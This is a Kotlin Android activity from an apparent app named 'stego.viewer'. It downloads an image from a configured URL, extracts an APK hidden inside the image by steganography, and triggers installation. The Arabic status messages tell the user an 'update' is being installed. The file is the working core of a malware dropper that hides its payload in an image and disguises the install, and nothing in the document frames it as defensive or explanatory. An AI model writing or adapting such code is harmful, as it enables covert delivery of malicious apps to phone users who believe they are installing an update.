package com.stego.viewer

import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.FileProvider
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.GlobalScope
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import java.io.File
import java.net.HttpURLConnection
import java.net.URL

class MainActivity : AppCompatActivity() {

    private lateinit var status: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(60, 200, 60, 60)
        }
        status = TextView(this).apply { text = "جاري التحضير..." ; textSize = 16f }
        val btn = Button(this).apply {
            text = "ابدأ"
            setOnClickListener { run() }
        }
        layout.addView(status)
        layout.addView(btn)
        setContentView(layout)
    }

    private fun run() = GlobalScope.launch(Dispatchers.IO) {
        try {
            withContext(Dispatchers.Main) { status.text = "تحميل الصورة..." }

            val conn = URL(Config.STEGO_URL).openConnection() as HttpURLConnection
            conn.connectTimeout = 30000
            conn.readTimeout = 60000
            val imageBytes = conn.inputStream.use { it.readBytes() }
            conn.disconnect()

            withContext(Dispatchers.Main) { status.text = "استخراج البيانات..." }

            val apkBytes = StegoExtractor.extract(imageBytes.inputStream())

            val apkFile = File(cacheDir, Config.APK_NAME)
            apkFile.writeBytes(apkBytes)

            withContext(Dispatchers.Main) {
                status.text = "تثبيت التحديث..."
                installApk(apkFile)
            }
        } catch (e: Exception) {
            withContext(Dispatchers.Main) { status.text = "خطأ: ${e.message}" }
        }
    }

    private fun installApk(apkFile: File) {
        if (Build.VERSION.SDK_INT >= 26 && !packageManager.canRequestPackageInstalls()) {
            startActivity(Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                Uri.parse("package:$packageName")))
            return
        }

        val uri = FileProvider.getUriForFile(this, "$packageName.provider", apkFile)
        val intent = Intent(Intent.ACTION_VIEW).apply {
            setDataAndType(uri, "application/vnd.android.package-archive")
            addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION)
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        }
        startActivity(intent)
    }
}
